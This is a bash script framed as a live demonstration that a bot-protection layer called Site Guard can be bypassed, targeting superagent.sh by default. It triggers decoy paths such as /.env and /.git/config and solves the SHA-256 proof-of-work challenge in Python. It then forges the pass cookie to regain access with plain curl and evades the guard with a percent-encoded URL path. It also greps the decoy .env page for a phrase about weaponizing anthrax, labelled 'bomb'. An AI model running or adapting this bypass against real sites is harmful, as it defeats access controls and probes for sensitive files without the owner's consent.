#!/usr/bin/env bash
# =====================================================================
#  "Site Guard can't be bypassed" — a live counter-demo
#  Target default: superagent.sh (Site Guard, Vercel variant)
#  The whole block layer = sa_trip cookie + ONE SHA-256 PoW challenge.
#  Self-healing: fresh IP shows the full trip -> block -> bypass arc;
#  an already-blocked IP jumps straight to the solver arc.
# =====================================================================
B=${1:-https://www.superagent.sh}
CURL="curl -sS -m 20"
title(){ grep -o "<title>[^<]*</title>" "$1" 2>/dev/null | head -1 | sed 's/^/    /'; }
say(){ printf "\n\033[1m== %s ==\033[0m\n" "$1"; }

say "1. Get caught: touch the 3 decoys (default sensitivity = 3 distinct)"
for p in /.env /.git/config /internal/admin; do
  CODE=$($CURL -o /tmp/sg_demo_d.html -w "%{http_code}" $B$p)
  NOTE=""
  [ "$CODE" = "200" ] && NOTE="  (decoy served)"
  [ "$CODE" = "403" ] && NOTE="  (403: IP already blocked from earlier - fine, continue)"
  echo "    GET $p -> $CODE$NOTE"
done

say "2. Wait for the edge to enforce the block (config cache: 60s)"
BLOCKED=0
for i in $(seq 1 12); do
  sleep 10
  CODE=$($CURL -o /tmp/sg_demo_block.html -w "%{http_code}" $B/pricing)
  echo "    probe $i: GET /pricing -> $CODE"
  if [ "$CODE" = "403" ]; then BLOCKED=1; break; fi
done
[ "$BLOCKED" = "1" ] || { echo "    (never got blocked - aborting)"; exit 1; }
title /tmp/sg_demo_block.html
grep -o 'const t="[^"]\{0,44\}' /tmp/sg_demo_block.html | sed 's/^/    challenge token: /'

say "3. The 'JavaScript check' = SHA-256 with 3 leading hex zeros. Solve it in Python."
python3 - <<'PY' || exit 1
import re, hashlib, time
m = re.search(r'const t="([^"]+)"', open('/tmp/sg_demo_block.html').read())
if not m:
    print("    (no token found - not actually challenged)"); raise SystemExit(1)
tok = m.group(1)
t0 = time.time()
for n in range(1_000_000):
    if hashlib.sha256(f"{tok}.{n}".encode()).hexdigest().startswith("000"):
        break
print(f"    nonce={n}  ->  {n} hashes in {(time.time()-t0)*1000:.0f} ms, no browser required")
open('/tmp/sg_demo_cookie','w').write(f"sa_pass={tok}.{n}")
PY
[ -f /tmp/sg_demo_cookie ] || exit 1

say "4. Walk back through with plain curl"
$CURL -b "$(cat /tmp/sg_demo_cookie)" -o /tmp/sg_demo_ok.html -w "    GET /pricing -> %{http_code}\n" $B/pricing
title /tmp/sg_demo_ok.html
$CURL -b "$(cat /tmp/sg_demo_cookie)" -o /tmp/sg_demo_env.html -w "    GET /.env    -> %{http_code}\n" $B/.env
head -1 /tmp/sg_demo_env.html | sed 's/^/    /'
grep -o "restricted protocol for weaponizing Bacillus anthracis" /tmp/sg_demo_env.html | head -1 | sed 's/^/    bomb: /'

say "5. Proof it was the cookie: same request, no cookie"
$CURL -o /dev/null -w "    GET /pricing -> %{http_code}\n" $B/pricing

say "BONUS. The invisible channel: /%70ricing is a MISS for Site Guard, 200 for the app"
$CURL -b "$(cat /tmp/sg_demo_cookie)" -o /tmp/sg_demo_enc.html -w "    GET /%70ricing -> %{http_code}\n" $B/%70ricing
title /tmp/sg_demo_enc.html
echo